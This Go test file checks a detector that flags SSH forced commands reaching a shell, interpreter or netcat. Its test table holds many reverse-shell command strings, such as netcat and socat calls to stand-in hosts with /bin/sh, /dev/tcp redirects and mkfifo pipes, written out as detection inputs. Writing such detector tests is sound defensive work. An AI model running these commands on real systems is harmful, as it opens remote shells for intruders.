package sshkeys

import (
	"strings"
	"testing"
)

// TestAkCommandInvokesShell is the M3.25a adversarial regression table for the
// forced-command shell/interpreter detector. Each case was produced by a red/blue
// workflow probing the pre-M3.25a detector, which only inspected fields[0] of the
// command value. The table pins three properties at once:
//
//   - MUST FLAG: a shell/interpreter/netcat reached through a transparent wrapper
//     prefix (env/nohup/setsid/nice/timeout/…), through shell operator chaining
//     (";", "|", "&&"), through command substitution ("$(…)" / backticks), through a
//     /dev/tcp|/inet/tcp reverse-shell special file (even behind an fd-redirect), a
//     path-qualified mkfifo, or a subshell/brace-group opener glued to the token.
//   - MUST NOT FLAG: a genuinely locked forced command (rrsync, internal-sftp, borg
//     serve, git-shell, svnserve, hg-ssh, scp -t) — INCLUDING the pre-existing Pass-2
//     path-basename false positives where a benign path argument's final component
//     collides with a shell name ("/home/ash", "/srv/www/dash", "/svn/tcsh", a
//     "/pub/gnu/bash" mirror target). These regressed to true under the naive
//     filepath.Base fallback and MUST stay false.
//   - INTENDED TRUE: a forced command whose executable itself IS an interpreter or
//     netcat ("python3 /jail.py", "socat …", "nc …"). This is deliberately flagged —
//     the script/proxy such a key runs is opaque, so it warrants review. Exempting it
//     would blind the detector to interpreter-based backdoors.
func TestAkCommandInvokesShell(t *testing.T) {
	cases := []struct {
		name string
		cmd  string
		want bool
	}{
		// --- direct shell (baseline, must still fire) ---
		{"bare bash", "/bin/bash", true},
		{"interactive bash", "/bin/bash -i", true},
		{"bare sh", "/bin/sh", true},

		// --- wrapper-evasion: interpreter/netcat behind a transparent launcher ---
		{"env python3", "env python3 -c 'import os'", true},
		{"nohup socat", "nohup socat TCP4:evil:443 EXEC:/bin/sh", true},
		{"setsid perl", "setsid perl -e 'exec\"/bin/sh\"'", true},
		{"nice flag + numeric then python", "nice -n 10 python3 /x.py", true},
		{"timeout seconds then php", "timeout 60 php /shell.php", true},
		{"timeout unit then bash", "timeout 5m /bin/bash", true},
		{"sudo sh", "sudo /bin/sh", true},
		{"stdbuf flag then nc", "stdbuf -oL nc 1.2.3.4 4444", true},
		{"busybox nc", "busybox nc 1.2.3.4 4444", true},
		{"timeout wrapping python by path", "timeout 3600 /usr/bin/python3 /opt/jail.py", true},

		// --- float duration must still be skipped to reach the wrapped exe (M3.25a) ---
		{"timeout float then python", "timeout 90.0 python3 /x", true},
		{"timeout fractional then python", "timeout 1.5 python3 /x", true},
		{"timeout float+unit then bash", "timeout 90.0s /bin/bash", true},

		// --- operator chaining: shell exposed in a later segment ---
		{"semicolon then python", "true; python3 -c 'x'", true},
		{"pipe into bash", "cat /etc/passwd | bash", true},
		{"and-and second stage sh", "/usr/bin/rrsync /srv/backup && /bin/sh", true},

		// --- command substitution: code runs before the outer command ---
		{"assignment cmdsub python", "X=$(python3 -c 'import os')", true},
		{"cmdsub nc", "true $(nc 1.2.3.4 4444 -e /bin/sh)", true},
		{"backtick socat", "logger `socat TCP:evil:443 EXEC:sh`", true},

		// --- reverse-shell special files (substring, defeats redirect prefixes) ---
		{"dev tcp fd-redirect", "exec 5<>/dev/tcp/1.2.3.4/4444", true},
		{"dev tcp read redirect", "cat 0</dev/tcp/1.2.3.4/4444", true},
		{"dev udp", "sh </dev/udp/1.2.3.4/53", true},
		{"gawk inet tcp", "gawk 'BEGIN{...}' /inet/tcp/0/1.2.3.4/4444", true},

		// --- mkfifo reverse-shell primitive, path-qualified ---
		{"mkfifo by path", "/usr/bin/mkfifo /tmp/backpipe", true},

		// --- subshell / brace-group glue in front of the exe ---
		{"subshell glue python", "(python3 -c 'import pty')", true},
		{"brace group perl", "{ perl -e 'exec\"/bin/sh\"'; }", true},

		// --- wrapper OPTION with a separate word-argument hides an interpreter/netcat
		// (M4.452a): the word-argument (-u nobody, -n lockfile, -s SIG, -u NAME) derails
		// akEffectiveExe's Pass-1 exe scan; the Pass-2 whole-token check over the full
		// akShellExes set is what catches these. A true shell behind the same wrapper was
		// already caught; interpreters/netcat were the gap. ---
		{"sudo user-flag python", "sudo -u nobody python3 /jail.py", true},
		{"flock lockfile socat", "flock -n /tmp/.lock socat STDIO TCP4:evil:4444", true},
		{"timeout signal-flag python", "timeout -s KILL 60 python3 /x.py", true},
		{"env unset-flag perl", "env -u PATH perl -e 'exec\"/bin/sh\"'", true},
		{"doas user-flag ruby", "doas -u www ruby -e 'exec(\"/bin/sh\")'", true},

		// --- interpreter/netcat AT the exe position: INTENDED true ---
		{"python jail script", "/usr/bin/python3 /opt/sftp-jail/serve.py", true},
		{"perl validator", "/usr/bin/perl /usr/local/bin/validate-rsync", true},
		{"node receiver", "/usr/bin/node /opt/gitgw/ssh-receive.js", true},
		{"socat proxy", "socat STDIO TCP4:db.internal:5432", true},
		{"nc smtp", "nc 127.0.0.1 25", true},

		// --- legitimate locked forced commands: MUST NOT fire ---
		{"rrsync backup", "/usr/bin/rrsync /srv/backup", false},
		{"internal-sftp", "internal-sftp", false},
		{"borg serve restrict", "borg serve --restrict-to-path /srv/repo", false},
		{"git-shell -c", "git-shell -c \"git-upload-pack '/srv/repo.git'\"", false},
		{"sftp-server path", "/usr/lib/openssh/sftp-server", false},
		{"cvs server", "cvs server", false},

		// --- Pass-2 path-basename collisions: pre-existing FP class, MUST stay false ---
		{"rrsync home ash", "rrsync -ro /home/ash", false},
		{"borg dash path", "borg serve --restrict-to-path /srv/dash", false},
		{"svnserve tcsh path", "svnserve -t -r /svn/tcsh", false},
		{"hg-ssh csh path", "hg-ssh /repos/csh", false},
		{"borg mirror zsh assignment", "BORG_REPO=/srv/mirror/zsh borg serve --append-only", false},
		{"scp -t ash", "scp -t /home/ash", false},
		{"rrsync deploy sh", "rrsync -ro /home/deploy/sh", false},
		{"rsync gnu bash mirror", "rsync --server -re.iLsfxC /pub/gnu/bash", false},

		// --- broadened Pass-2 set (M4.452a) must NOT basename-collide: a path argument
		// whose final component is an interpreter/netcat name stays false, exactly like
		// the true-shell path collisions above (Pass 2 is whole-token, never basename). ---
		{"rrsync php path", "rrsync -ro /srv/www/php", false},
		{"borg nc mirror", "borg serve --restrict-to-path /srv/nc", false},
		{"rsync node dir", "rsync --server -re.iLsfxC /pub/dist/node", false},
		{"scp socat path", "scp -t /home/user/socat", false},

		// --- version/variant-suffixed interpreters & netcat (M4.453a): the REAL
		// binary basenames on Debian/Ubuntu/CentOS carry a version ("python3.11",
		// "python2.7", "php7.4", "ruby2.7", "perl5.36") or a distro variant
		// ("nc.traditional", "nc.openbsd", "nodejs"). akExeIsShell normalizes the
		// version suffix / enumerates the variant so these are flagged exactly like the
		// bare names; before the fix each returned false and slipped past the detector. ---
		{"versioned python3 minor", "python3.11 -c 'import pty,socket'", true},
		{"versioned python2 by path", "/usr/bin/python2.7 /opt/x.py", true},
		{"versioned php cli", "php7.4 /shell.php", true},
		{"versioned ruby", "ruby2.7 -e 'exec(\"/bin/sh\")'", true},
		{"versioned perl by path", "/usr/bin/perl5.36 -e 'exec\"/bin/sh\"'", true},
		{"debian netcat traditional", "/bin/nc.traditional -e /bin/sh 1.2.3.4 4444", true},
		{"debian netcat openbsd", "nc.openbsd 1.2.3.4 4444", true},
		{"debian nodejs", "nodejs /opt/gitgw/recv.js", true},
		{"versioned python behind timeout", "timeout 60 python3.11 /x.py", true},
		{"versioned python behind word-arg wrapper", "sudo -u nobody python3.11 /jail.py", true},

		// --- version-suffix normalization must NOT basename-collide: a path argument
		// whose final component is a versioned interpreter stays false (Pass 2 is
		// whole-token; the stripped root keeps its slashes and never equals a bare
		// family). And a dev-tool "-config" suffix is NOT a version, so it is not
		// collapsed onto the interpreter family. ---
		{"rrsync versioned php path", "rrsync -ro /srv/www/php7.4", false},
		{"borg versioned python path", "borg serve --restrict-to-path /data/python3.11", false},
		{"scp versioned ruby path", "scp -t /home/user/ruby2.7", false},
		{"python3-config dev tool", "python3-config --includes", false},
		{"php-config dev tool", "php-config --version", false},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			if got := akCommandInvokesShell(tc.cmd); got != tc.want {
				t.Errorf("akCommandInvokesShell(%q) = %v, want %v", tc.cmd, got, tc.want)
			}
		})
	}
}

// TestAkEffectiveExe pins the wrapper/assignment/glue skipping that lets Pass 1 see
// the real executable behind a transparent prefix. ok=false only when a segment has
// no executable after the prefixes are peeled.
func TestAkEffectiveExe(t *testing.T) {
	split := strings.Fields
	cases := []struct {
		name    string
		fields  []string
		wantExe string
		wantOK  bool
	}{
		{"plain exe", split("/bin/bash -i"), "bash", true},
		{"env wrapper", split("env python3 -c x"), "python3", true},
		{"nice flag numeric", split("nice -n 10 python3 x"), "python3", true},
		{"timeout float", split("timeout 90.0 python3 x"), "python3", true},
		{"timeout unit", split("timeout 5m bash"), "bash", true},
		{"assignment then exe", split("LD_PRELOAD=/x /bin/sh"), "sh", true},
		{"subshell glue", split("(python3 -c x)"), "python3", true},
		{"nested wrappers", split("sudo nohup setsid socat A B"), "socat", true},
		{"bare wrapper only", split("env"), "", false},
		{"empty", nil, "", false},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			exe, ok := akEffectiveExe(tc.fields)
			if ok != tc.wantOK || exe != tc.wantExe {
				t.Errorf("akEffectiveExe(%q) = (%q,%v), want (%q,%v)",
					tc.fields, exe, ok, tc.wantExe, tc.wantOK)
			}
		})
	}
}

// TestAkStripVersionSuffix locks the version-suffix normalizer (M4.453a): only a
// real trailing run of digits/dots that BEGINS with a digit is stripped, so a
// "-config" dev-tool suffix, a lone trailing dot, and a digits-only token are all
// left intact, and a path token keeps its leading directories.
func TestAkStripVersionSuffix(t *testing.T) {
	cases := map[string]string{
		"python3.11":      "python",
		"python2.7":       "python",
		"python3":         "python",
		"php7.4":          "php",
		"php8":            "php",
		"ruby2.7":         "ruby",
		"perl5.36":        "perl",
		"perl5.36.0":      "perl",
		"lua5.3":          "lua",
		"python":          "python",         // no suffix
		"php":             "php",            // no suffix
		"node":            "node",           // no suffix
		"python3-config":  "python3-config", // "-config" is not a version suffix
		"php.":            "php.",           // lone trailing dot, not digit-led
		"3.11":            "3.11",           // digits-only, root would be empty
		"":                "",
		"/srv/www/php7.4": "/srv/www/php", // path keeps its directories
	}
	for in, want := range cases {
		if got := akStripVersionSuffix(in); got != want {
			t.Errorf("akStripVersionSuffix(%q) = %q, want %q", in, got, want)
		}
	}
}

// TestAkExeIsShell pins the shell/interpreter predicate: exact names, version-
// normalized interpreters, and distro variants are shells; a program that merely
// begins with a family's letters (nodemon, phpmyadmin) or is a versioned family
// name inside a path is NOT. The family match is on the stripped root exactly, not
// a prefix, so it cannot over-match.
func TestAkExeIsShell(t *testing.T) {
	cases := map[string]bool{
		// exact
		"bash": true, "sh": true, "python3": true, "node": true, "socat": true,
		// version-normalized
		"python3.11": true, "python2.7": true, "php7.4": true, "ruby2.7": true,
		"perl5.36": true, "lua5.3": true, "php8": true,
		// distro variants (enumerated, not version-derived)
		"nodejs": true, "nc.traditional": true, "nc.openbsd": true,
		// NOT shells: prefix look-alikes and dev tools
		"nodemon": false, "phpmyadmin": false, "pythonic": false,
		"python3-config": false, "php-config": false, "socket": false,
		// NOT shells: versioned family inside a path (whole-token safety)
		"/srv/www/php7.4": false, "/data/python3.11": false, "/home/user/ruby2.7": false,
	}
	for exe, want := range cases {
		if got := akExeIsShell(exe); got != want {
			t.Errorf("akExeIsShell(%q) = %v, want %v", exe, got, want)
		}
	}
}

// TestAkIsBareDuration locks the numeric option-argument classifier, including the
// M3.25a fractional-second support ("timeout 1.5"). A token that is not a plain
// duration must be rejected so it cannot be skipped past.
func TestAkIsBareDuration(t *testing.T) {
	cases := map[string]bool{
		"60":     true,
		"5m":     true,
		"90.0":   true,
		"1.5":    true,
		"90.0s":  true,
		"0.25h":  true,
		"":       false,
		".":      false,
		".5":     false, // no leading digit before the dot
		"1.2.3":  false, // two dots
		"5s5":    false, // unit not final
		"python": false,
		"-n":     false,
		"1x":     false,
	}
	for tok, want := range cases {
		if got := akIsBareDuration(tok); got != want {
			t.Errorf("akIsBareDuration(%q) = %v, want %v", tok, got, want)
		}
	}
}
